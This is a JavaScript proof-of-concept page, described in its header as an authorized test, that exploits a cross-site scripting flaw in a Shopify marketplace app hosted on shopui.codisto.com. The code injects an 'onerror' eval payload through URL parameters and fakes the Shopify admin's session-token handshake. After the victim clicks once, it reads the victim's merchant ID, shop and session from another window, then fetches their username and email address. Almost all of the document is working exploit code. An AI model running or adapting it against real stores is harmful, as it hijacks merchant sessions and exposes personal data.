/* Authorized security test, our own two development stores only. Holds no secrets.
   Page address: /pages/zq-2070#r=title|cat & m=control|alert|start&a=ATTACKER_MERCHANT&s=ATTACKER_SESSION&t=ATTACKER_TOKEN */
var d0=document.getElementById('zq2070');
d0.innerHTML='<p>Security test page of our own development store.</p><button id="zqgo" style="font-size:20px;padding:10px 24px">Open</button><pre id="zqlog" style="white-space:pre-wrap;word-break:break-all;font-size:14px;line-height:1.4"></pre>';
(function(){
  var p=new URLSearchParams(location.hash.slice(1)), m=p.get('m')||'alert', L=document.getElementById('zqlog'), B=document.getElementById('zqgo');
  function log(x){L.textContent+=x+'\n';}
  /* The victim's one click: the attack page opens in a second window, this window goes to the victim's own app.
     The link has no store name in it. The admin opens the store the victim used last. */
  if(m==='start'){ B.onclick=function(){ p.set('m','impact'); window.open(location.pathname+'#'+p.toString(),'zqattack');
    location.href='https://admin.shopify.com/apps/shopify-marketplace-connect/home'; }; return; }
  B.remove();
  var O='https://shopui.codisto.com';
  /* Runs on shopui.codisto.com inside the attacker's frame. Looks for the victim's app frame in the other window. */
  function steal(){
    if(window.zqdone) return; window.zqdone=1;
    var n=0,i=setInterval(function(){ n++; var o=parent.opener,k,w;
      try{ for(k=0;k<o.length;k++){ try{ w=o[k]; if(w.Codisto&&w.Codisto.MerchantID&&/session=/.test(w.location.search)){ clearInterval(i);
        var q=new URLSearchParams(w.location.search);
        parent.postMessage({zq:1,text:'script runs on '+document.domain+' in the attacker\'s frame, merchant '+Codisto.MerchantID+'\nread from the victim\'s window '+w.location.origin+w.location.pathname+'\n  merchant='+w.Codisto.MerchantID+'\n  shop='+q.get('shop')+'\n  session='+q.get('session')},'*');
        fetch('/'+w.Codisto.MerchantID+'/status?session='+q.get('session')).then(function(r){return r.json();}).then(function(j){
          parent.postMessage({zq:1,text:'GET /'+w.Codisto.MerchantID+'/status with that session\n  username='+j.username+'\n  emailaddress='+j.emailaddress},'*');
          setTimeout(function(){alert(document.domain);},2500); });
        return; } }catch(e){} } }catch(e){ }
      if(n>60){clearInterval(i);parent.postMessage({zq:1,text:'nothing found'},'*');} },500);
  }
  var code=m==='impact'?'('+steal+')()':'if(!window.zqdone){window.zqdone=1;alert(document.domain)}';
  var html=m==='control'?'<div id=content><b>control, no script</b></div>':'<div id=content><img src=x onerror=eval(decodeURIComponent(location.hash.slice(1)))></div>';
  var u=O+'/'+p.get('a')+'/'+(p.get('r')==='cat'?'targetplus/categorysearch?search=shirt&categoryid=':'titleresult?ids=%5B1%5D&value=')+encodeURIComponent(html)+'&embedded=1&host='+btoa(location.host+'/admin').replace(/=+$/,'')+'&session='+p.get('s');
  var f=document.createElement('iframe'), sent=0; f.style.cssText='width:100%;height:220px'; f.src=u;
  /* This page plays the Shopify admin for App Bridge and hands over the attacker's own token. */
  addEventListener('message',function(e){ if(e.origin!==O) return; var d=e.data||{}; if(d.zq){ log(d.text); return; }
    var a=d.payload||{}; if(a.type==='APP::SESSION_TOKEN::REQUEST'){ ++sent;
      e.source.postMessage({type:'dispatch',payload:{type:'APP::SESSION_TOKEN::RESPOND',group:'SessionToken',payload:{sessionToken:p.get('t')}}},O);
      if(sent===1) setTimeout(function(){ f.src=u+'#'+encodeURIComponent(code); },5000); } });
  d0.insertBefore(f,d0.firstChild);
})();
